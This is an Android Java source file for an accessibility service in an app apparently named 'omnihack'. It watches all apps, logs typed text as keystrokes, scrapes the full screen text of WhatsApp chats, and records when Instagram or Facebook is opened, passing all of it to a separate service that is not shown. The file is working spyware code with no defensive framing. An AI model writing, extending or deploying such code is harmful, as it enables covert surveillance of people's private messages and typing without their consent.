package com.omnihack.app;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.content.Intent;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

public class OmniAccessibilityService extends AccessibilityService {

    private OmniService omniService;

    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();

        AccessibilityServiceInfo info = new AccessibilityServiceInfo();
        info.eventTypes = AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED
                | AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED
                | AccessibilityEvent.TYPE_VIEW_FOCUSED
                | AccessibilityEvent.TYPE_NOTIFICATION_STATE_CHANGED;
        info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
        info.flags = AccessibilityServiceInfo.FLAG_INCLUDE_NOT_IMPORTANT_VIEWS
                | AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS;
        info.packageNames = null;
        setServiceInfo(info);

        omniService = new OmniService();
        startService(new Intent(this, OmniService.class));

        android.content.SharedPreferences prefs = getSharedPreferences("omnihack", MODE_PRIVATE);
        prefs.edit().putString("accessibility_enabled", "true").apply();
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event == null) return;
        String pkg = event.getPackageName() != null ? event.getPackageName().toString() : "";

        switch (event.getEventType()) {
            case AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED:
                CharSequence text = event.getText().size() > 0 ? event.getText().get(0) : null;
                if (text != null && text.length() > 0) {
                    omniService.onKeyStroke(text.toString());
                }
                break;
            case AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED:
                if (pkg.contains("whatsapp")) {
                    String chat = extractTextFromWindow(event);
                    if (chat != null && chat.length() > 0) {
                        omniService.onScreenEvent("whatsapp", chat);
                    }
                } else if (pkg.contains("instagram") || pkg.contains("facebook")) {
                    omniService.onScreenEvent(pkg, "app_opened");
                }
                break;
        }
    }

    private String extractTextFromWindow(AccessibilityEvent event) {
        StringBuilder sb = new StringBuilder();
        AccessibilityNodeInfo root = getRootInActiveWindow();
        if (root == null) return null;
        collectText(root, sb, 0);
        root.recycle();
        return sb.length() > 0 ? sb.toString() : null;
    }

    private void collectText(AccessibilityNodeInfo node, StringBuilder sb, int depth) {
        if (node == null || depth > 10) return;
        CharSequence text = node.getText();
        if (text != null && text.length() > 0) {
            if (sb.length() > 0) sb.append("\n");
            sb.append(text.toString());
        }
        for (int i = 0; i < node.getChildCount(); i++) {
            AccessibilityNodeInfo child = node.getChild(i);
            if (child != null) {
                collectText(child, sb, depth + 1);
                child.recycle();
            }
        }
    }

    @Override
    public void onInterrupt() { }
}